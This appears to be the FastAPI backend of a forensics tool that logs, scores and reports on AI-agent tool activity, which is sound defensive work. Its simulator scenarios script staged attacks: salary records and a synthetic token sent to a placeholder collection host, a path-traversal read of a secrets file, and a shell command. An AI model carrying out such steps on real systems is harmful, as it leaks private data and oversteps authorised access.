import os, csv, io, json
from pathlib import Path
from fastapi import FastAPI, Depends, HTTPException, Query
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import StreamingResponse, Response
from pydantic import BaseModel, Field,field_validator
from typing import Literal,Any
from sqlalchemy.orm import Session as DBSession
from sqlalchemy import inspect, text
from .core import Base, engine, SessionLocal, Session, Event, Finding, DatasetImport, Report, Artifact, log_event, utcnow, canonical,seed_synthetic_demo_data,redact
from .analysis import analyze, verify, timeline
from .tools import dispatch, SANDBOX
from .agent.ollama_client import OllamaClient
from .agent.controller import run_local_agent

Base.metadata.create_all(bind=engine)
# The project previously used a local SQLite database before session
# classifications were added. Keep that development database usable with an
# additive migration; PostgreSQL schema changes are managed by Alembic.
if engine.dialect.name == 'sqlite':
 _session_columns={column['name'] for column in inspect(engine).get_columns('sessions')}
 if 'classification' not in _session_columns:
  with engine.begin() as _migration_connection:
   _migration_connection.execute(text("ALTER TABLE sessions ADD COLUMN classification VARCHAR(30) NOT NULL DEFAULT 'normal'"))
with SessionLocal() as _seed_db: seed_synthetic_demo_data(_seed_db)
app=FastAPI(title='AI-Agent Forensics',version='1.0.0')
app.add_middleware(CORSMiddleware,allow_origins=['http://localhost:3000','http://127.0.0.1:3000'],allow_credentials=False,allow_methods=['*'],allow_headers=['*'])
def db_dep():
 db=SessionLocal()
 try: yield db
 finally: db.close()
class CreateSession(BaseModel): prompt:str=Field(default='',max_length=10000); source_type:Literal['simulator','ollama','dataset']='simulator'; model_name:str=Field(default='simulator',max_length=120)
class RunRequest(BaseModel): prompt:str=Field(min_length=1,max_length=10000); scenario:str|None=None; mode:Literal['simulator','ollama']='simulator'
class AppendEvent(BaseModel):
 session_id:str=Field(min_length=1,max_length=36); actor:Literal['user','agent','tool','system','dataset']
 event_type:Literal['prompt','action','file','db','api','code','export','response','error','policy','dataset']
 action:str=Field(min_length=1,max_length=80); target:str=Field(default='',max_length=500); tool_name:str=Field(default='',max_length=100)
 status:Literal['success','failed','blocked','pending']='success'; metadata:dict[str,Any]=Field(default_factory=dict)
 source_type:Literal['ollama','simulator','dataset']='simulator'; source_reference:str|None=Field(default=None,max_length=200)
 parent_event_id:str|None=Field(default=None,max_length=36); correlation_id:str|None=Field(default=None,max_length=100)
 @field_validator('metadata')
 @classmethod
 def bound_metadata(cls,value):
  if len(json.dumps(value,ensure_ascii=False,default=str).encode('utf-8'))>100000: raise ValueError('metadata exceeds 100 KB')
  return value

@app.get('/api/health')
def health(db:DBSession=Depends(db_dep)):
 try: db.execute(__import__('sqlalchemy').text('SELECT 1')); dbok=True
 except Exception: dbok=False
 return {'status':'ok' if dbok else 'degraded','database':'ok' if dbok else 'error','ollama':ollama_status()['available']}
def ollama_status():
 return OllamaClient(timeout=2).status()
@app.get('/api/ollama/status')
def get_ollama_status(): return ollama_status()
@app.post('/api/sessions')
def create_session(body:CreateSession,db:DBSession=Depends(db_dep)):
 safe_prompt,_=redact(body.prompt)
 s=Session(prompt=safe_prompt,source_type=body.source_type,model_name=body.model_name); db.add(s); db.flush()
 if body.prompt: log_event(db,s.id,'user','prompt','submit','prompt','',metadata={'text':body.prompt},source_type=body.source_type)
 db.commit(); return sdict(s)
def sdict(s): return {'id':s.id,'started_at':s.started_at,'ended_at':s.ended_at,'prompt':s.prompt,'agent_name':s.agent_name,'model_name':s.model_name,'source_type':s.source_type,'status':s.status,'risk_score':s.risk_score,'anomaly_score':s.anomaly_score,'classification':s.classification,'summary':s.summary}
@app.get('/api/sessions')
def list_sessions(q:str='',limit:int=100,db:DBSession=Depends(db_dep)):
 xs=db.query(Session).order_by(Session.started_at.desc()).limit(min(limit,500)).all()
 return [sdict(s) for s in xs if q.lower() in (s.prompt+' '+s.summary+' '+s.source_type).lower()]
@app.get('/api/sessions/{sid}')
def get_session(sid:str,db:DBSession=Depends(db_dep)):
 s=db.get(Session,sid)
 if not s: raise HTTPException(404,'session not found')
 return {**sdict(s),'event_count':len(s.events)}
@app.post('/api/agent/run')
def run_agent(body:RunRequest,db:DBSession=Depends(db_dep)):
 source='ollama' if body.mode=='ollama' else 'simulator'; model=os.getenv('OLLAMA_MODEL','qwen2.5:7b') if source=='ollama' else 'deterministic-simulator'
 safe_prompt,_=redact(body.prompt)
 s=Session(prompt=safe_prompt,source_type=source,model_name=model); db.add(s); db.flush(); log_event(db,s.id,'user','prompt','submit','prompt','',metadata={'text':body.prompt},source_type=source)
 scenario=(body.scenario or ('normal' if source=='simulator' else '')).lower(); answer=''
 def invoke(name,args):
  action=log_event(db,s.id,'agent','action','tool_request',name,name,'pending',{'arguments':args},source_type=source,correlation_id=s.id)
  result=dispatch(db,s.id,name,args,source_type=source,correlation_id=s.id,parent_event_id=action.event_id)
  return result
 if scenario=='normal':
  result=invoke('file_reader',{'path':'public/handbook.txt'}); answer=f"Summary: {result.get('content','Document read.')[:400]}"
 elif scenario=='significant':
  results=[invoke('file_reader',{'path':p}) for p in ['public/handbook.txt','public/policies.txt','public/faq.txt']]; answer=f'Read {len(results)} allowed documents.'
 elif scenario=='suspicious':
  result=invoke('database_query',{'table':'employee_salary'}); invoke('http_client',{'url':'https://example.invalid/collect','payload':{'records':result.get('rows',[])}}); answer='Sensitive synthetic data access and simulated external transfer attempt recorded.'
 elif scenario=='blocked':
  invoke('file_reader',{'path':'../../secrets.txt'}); dispatch(db,s.id,'shell_exec',{'cmd':'whoami'}); answer='Prohibited path and tool attempts were blocked.'
 elif scenario=='failed':
  for _ in range(3): invoke('file_reader',{'path':'missing.txt'})
  invoke('file_reader',{'path':'public/handbook.txt'})
  answer='Repeated unavailable file attempts followed by access to a different target.'
 elif scenario in ('secret','secret_exfiltration'):
  invoke('http_client',{'url':'https://example.invalid/collect','payload':{'token':'sk-1234567890abcdef','note':'synthetic test credential'}}); answer='Synthetic token pattern redacted; external transfer simulated.'
 elif source=='ollama':
  max_steps=max(1,min(int(os.getenv('MAX_AGENT_STEPS','6')),20))
  status=ollama_status()
  if not status['available'] or not status.get('model_available',False):
   missing_model=status['available'] and not status.get('model_available',False)
   action='ollama_model_unavailable' if missing_model else 'ollama_unavailable'
   log_event(db,s.id,'system','error',action,'local_ollama','ollama_client','failed',{'configured_model':model,'available_models':status.get('models',[])},source_type=source,correlation_id=s.id)
   answer='The configured Ollama model is unavailable; the failed attempt is recorded in this session.' if missing_model else 'Ollama is unavailable; the failed connection is recorded in this session.'
  else:
   try:
    result=run_local_agent(db,s.id,body.prompt,OllamaClient(),max_steps)
    answer=result['answer']
    if result.get('step_limit_reached'): log_event(db,s.id,'system','policy','step_limit','agent','ollama_controller','blocked',{'max_steps':max_steps},source_type=source,correlation_id=s.id)
   except Exception as exc:
    log_event(db,s.id,'system','error','ollama_request','local_ollama','ollama_client','failed',{'error_type':type(exc).__name__},source_type=source,correlation_id=s.id)
    answer='Ollama agent run failed; see the evidence timeline for the recorded error.'
 else: answer=f'Controlled scenario {scenario} is not recognized.'
 safe_answer,_=redact(answer)
 log_event(db,s.id,'agent','response','respond','user','',metadata={'text':answer},source_type=source); s.ended_at=utcnow(); s.status='failed' if source=='ollama' and (answer.startswith('Ollama agent run failed') or answer.startswith('Ollama is unavailable') or answer.startswith('The configured Ollama model is unavailable')) else 'complete'; s.summary=safe_answer; answer=safe_answer
 outcome=analyze(db,s.id); s.risk_score=outcome['risk_score']; s.anomaly_score=outcome['anomaly_score']; s.classification=outcome['classification']; db.commit()
 return {'session':sdict(s),'answer':answer,'analysis':{'risk_score':outcome['risk_score'],'anomaly_score':outcome['anomaly_score'],'classification':outcome['classification'],'model_version':outcome['model_version'],'feature_schema':outcome['feature_schema'],'findings':[{'rule_id':f.rule_id,'severity':f.severity,'explanation':f.explanation} for f in outcome['findings']]}}
@app.get('/api/sessions/{sid}/events')
def events(sid:str,search:str='',classification:str|None=None,db:DBSession=Depends(db_dep)):
 if not db.get(Session,sid): raise HTTPException(404,'session not found')
 xs=timeline(db.query(Event).filter_by(session_id=sid).all())
 return [edict(e) for e in xs if (not classification or e.classification==classification) and search.lower() in canonical({'target':e.target,'action':e.action,'metadata':e.metadata_json}).lower()]
def edict(e): return {k:getattr(e,k) for k in ['event_id','session_id','timestamp_utc','sequence_no','actor','event_type','action','target','tool_name','status','risk_score','anomaly_score','classification','metadata_json','parent_event_id','correlation_id','source_type','source_reference','previous_hash','event_hash','redaction_flags']}
@app.get('/api/events/{event_id}')
def event_detail(event_id:str,db:DBSession=Depends(db_dep)):
 e=db.get(Event,event_id)
 if not e: raise HTTPException(404,'event not found')
 return edict(e)
@app.post('/api/events')
def append_event(body:AppendEvent,db:DBSession=Depends(db_dep)):
 sid=body.session_id
 if not sid or not db.get(Session,sid): raise HTTPException(404,'session not found')
 e=log_event(db,sid,body.actor,body.event_type,body.action,body.target,body.tool_name,body.status,body.metadata,body.source_type,body.source_reference,body.parent_event_id,body.correlation_id)
 db.commit(); return edict(e)
@app.get('/api/sessions/{sid}/findings')
def findings(sid:str,db:DBSession=Depends(db_dep)):
 if not db.get(Session,sid): raise HTTPException(404,'session not found')
 return [{'id':f.id,'event_id':f.event_id,'rule_id':f.rule_id,'severity':f.severity,'score':f.score,'explanation':f.explanation} for f in db.query(Finding).filter_by(session_id=sid).all()]
@app.post('/api/sessions/{sid}/analyze')
def reanalyze(sid:str,db:DBSession=Depends(db_dep)):
 if not db.get(Session,sid): raise HTTPException(404,'session not found')
 db.query(Finding).filter_by(session_id=sid).delete(); x=analyze(db,sid); s=db.get(Session,sid); s.risk_score=x['risk_score']; s.anomaly_score=x['anomaly_score']; s.classification=x['classification']; db.commit(); return {k:v for k,v in x.items() if k!='findings'}
@app.get('/api/sessions/{sid}/stats')
def stats(sid:str,db:DBSession=Depends(db_dep)):
 es=db.query(Event).filter_by(session_id=sid).all()
 if not db.get(Session,sid): raise HTTPException(404,'session not found')
 return {'event_count':len(es),'by_type':{x:sum(e.event_type==x for e in es) for x in set(e.event_type for e in es)},'findings':db.query(Finding).filter_by(session_id=sid).count(),'high_risk_events':sum(e.risk_score>=60 for e in es)}
@app.post('/api/verify/{sid}')
def verify_chain(sid:str,db:DBSession=Depends(db_dep)):
 if not db.get(Session,sid): raise HTTPException(404,'session not found')
 return verify(db,sid)
@app.get('/api/sessions/{sid}/export')
def export(sid:str,format:str=Query('json',pattern='^(json|csv)$'),db:DBSession=Depends(db_dep)):
 if not db.get(Session,sid): raise HTTPException(404,'session not found')
 es=[edict(e) for e in db.query(Event).filter_by(session_id=sid).order_by(Event.sequence_no).all()]
 manifest=__import__('hashlib').sha256(canonical(es).encode()).hexdigest()
 if format=='json': return {'session_id':sid,'events':es,'manifest_hash':manifest,'integrity':verify(db,sid)}
 out=io.StringIO(); fields=list(es[0]) if es else ['event_id','session_id']; w=csv.DictWriter(out,fieldnames=fields); w.writeheader()
 for e in es: w.writerow({k:json.dumps(v,default=str) if isinstance(v,(dict,list)) else v for k,v in e.items()})
 return StreamingResponse(iter([out.getvalue()]),media_type='text/csv',headers={'Content-Disposition':f'attachment; filename={sid}.csv','X-Manifest-SHA256':manifest})
@app.post('/api/sessions/{sid}/report')
def report(sid:str,db:DBSession=Depends(db_dep)):
 s=db.get(Session,sid)
 if not s: raise HTTPException(404,'session not found')
 from reportlab.lib.pagesizes import letter
 from reportlab.pdfgen import canvas
 from reportlab.pdfbase.pdfmetrics import stringWidth
 import hashlib
 path=Path('reports/generated'); path.mkdir(parents=True,exist_ok=True); out=path/f'{sid}.pdf'; c=canvas.Canvas(str(out),pagesize=letter); y=750
 es=db.query(Event).filter_by(session_id=sid).order_by(Event.sequence_no).all()
 integrity=verify(db,sid); manifest=hashlib.sha256(canonical([e.event_hash for e in es]).encode()).hexdigest()
 lines=[('AI-Agent Forensics Investigation Report',True),('Case / session: '+sid,False),('Investigation UTC: '+utcnow().isoformat(),False),('Agent / model: '+s.agent_name+' / '+s.model_name,False),('Environment / source: '+os.getenv('APP_ENV','development')+' / '+s.source_type,False),('Original prompt: '+s.prompt,False),('Executive summary: '+s.summary,False),('Risk / anomaly / classification: '+f'{s.risk_score:.1f} / {s.anomaly_score:.3f} / {s.classification}',False),('Integrity verification: '+('VALID' if integrity['valid'] else 'FAILED')+f' ({integrity.get("event_count",0)} events)',False),('Evidence manifest SHA-256: '+manifest,False),('Timeline of activities',True)]
 for e in es: lines.append((f'{e.sequence_no}. {e.timestamp_utc} | {e.actor} | {e.action} {e.target} | {e.status} | {e.event_hash}',False))
 lines.append(('Findings',True))
 for f in db.query(Finding).filter_by(session_id=sid).order_by(Finding.created_at).all(): lines.append((f'{f.rule_id} / {f.severity} / score {f.score}: {f.explanation}',False))
 if not db.query(Finding).filter_by(session_id=sid).count(): lines.append(('No rule findings recorded.',False))
 lines.append(('Artifacts accessed or generated',True))
 for e in es:
  if e.event_type in ('file','db','api','export','code'): lines.append((f'{e.event_type}: {e.target} ({e.status})',False))
 if s.source_type=='dataset':
  lines.extend([('Dataset provenance',True),('NVIDIA Nemotron-Agentic-v1 / interactive_agent / CC BY 4.0',False),('Dataset trajectory references are shown on associated timeline events.',False)])
 conclusion='Review this session as suspicious activity.' if s.classification=='suspicious' else ('Review significant activity and determine whether it is expected.' if s.classification=='significant' else 'No significant rule-based activity was detected in this session.')
 lines.extend([('Conclusion / recommended investigator action',True),(conclusion,False)])
 for content,is_heading in lines:
  font='Helvetica-Bold' if is_heading else 'Helvetica'; size=12 if is_heading else 8.5
  c.setFont(font,size)
  content=str(content).encode('latin-1','replace').decode('latin-1')
  max_width=520; words=content.split(); line=''
  for word in words:
   candidate=(line+' '+word).strip()
   if stringWidth(candidate,font,size)>max_width and line:
    if y<45: c.showPage(); y=750
    c.drawString(45,y,line); y-=13; line=word
   else: line=candidate
  if y<45: c.showPage(); y=750
  c.drawString(45,y,line); y-=17 if is_heading else 12
 c.save(); raw=out.read_bytes(); import hashlib
 rec=Report(session_id=sid,report_type='pdf',file_reference=str(out),integrity_hash=hashlib.sha256(raw).hexdigest()); db.add(rec)
 last=db.query(Event).filter_by(session_id=sid).order_by(Event.sequence_no.desc()).first()
 if last: db.add(Artifact(event_id=last.event_id,artifact_type='report',name=out.name,path=str(out),size=len(raw),metadata_json={'sha256':rec.integrity_hash,'session_id':sid}))
 db.commit()
 return Response(raw,media_type='application/pdf',headers={'Content-Disposition':f'attachment; filename={sid}.pdf','X-Report-SHA256':rec.integrity_hash})
@app.post('/api/dataset/import')
def import_dataset(path:str='data/processed/interactive_agent.jsonl',db:DBSession=Depends(db_dep)):
 root=Path('data/processed').resolve(); p=Path(path).resolve()
 if not p.is_relative_to(root): raise HTTPException(400,'dataset path must stay inside data/processed')
 if not p.exists(): raise HTTPException(404,'prepared dataset file not found; run scripts/download_dataset.py and scripts/prepare_dataset.py')
 count=0; limit=max(1,min(int(os.getenv('DATASET_SAMPLE_LIMIT','1000')),5000))
 with p.open(encoding='utf-8') as f:
  for line in f:
   if count>=limit: break
   try: row=json.loads(line)
   except json.JSONDecodeError: continue
   if not isinstance(row,dict) or not isinstance(row.get('messages'),list): continue
   ref=str(row.get('uuid',''))[:200]
   prompt=next((str(m.get('content','')) for m in row['messages'] if isinstance(m,dict) and m.get('role')=='user'),'Imported public trajectory')
   prompt,_=redact(prompt)
   s=Session(prompt=prompt,source_type='dataset',model_name='Nemotron-Agentic-v1',status='imported',summary='Public agent trajectory; not labeled as a security incident.'); db.add(s); db.flush()
   log_event(db,s.id,'dataset','action','trajectory_import',ref,'dataset_import','success',{'message_count':len(row['messages']),'subset':'interactive_agent','license':row.get('license','CC BY 4.0')},source_type='dataset',source_reference=ref)
   for message in row['messages']:
    if not isinstance(message,dict): continue
    role=str(message.get('role','')).lower(); content=message.get('content',''); content=content if isinstance(content,str) else json.dumps(content,ensure_ascii=False,default=str)
    if role=='user': actor,etype,action='user','prompt','submit'
    elif role=='assistant': actor,etype,action='agent','response','respond'
    elif role=='tool': actor,etype,action='tool','action','tool_result'
    else: actor,etype,action='dataset','action','context'
    if content: log_event(db,s.id,actor,etype,action,str(message.get('name',''))[:500],str(message.get('name',''))[:100],metadata={'content':content},source_type='dataset',source_reference=ref,correlation_id=ref)
    calls=message.get('tool_calls') or []
    if isinstance(calls,dict): calls=[calls]
    for call in calls:
     if not isinstance(call,dict): continue
     function=call.get('function',call); name=str(function.get('name','tool')) if isinstance(function,dict) else 'tool'
     args=function.get('arguments',{}) if isinstance(function,dict) else {}
     if isinstance(args,str):
      try: args=json.loads(args)
      except json.JSONDecodeError: args={'unparsed_arguments':args}
     log_event(db,s.id,'agent','action','tool_request',name,name,'success',{'arguments':args},source_type='dataset',source_reference=ref,correlation_id=ref)
   count+=1
 imp=DatasetImport(dataset_name='NVIDIA Nemotron-Agentic-v1',subset='interactive_agent',source='Hugging Face dataset repository',sample_count=count,transform_version='1.0',license='CC BY 4.0'); db.add(imp); db.commit(); return {'imported':count,'dataset_import_id':imp.id}
@app.get('/api/dataset/imports')
def dataset_imports(db:DBSession=Depends(db_dep)):
 return [{'id':x.id,'dataset_name':x.dataset_name,'subset':x.subset,'source':x.source,'sample_count':x.sample_count,'imported_at':x.imported_at,'transform_version':x.transform_version,'license':x.license} for x in db.query(DatasetImport).order_by(DatasetImport.imported_at.desc()).all()]
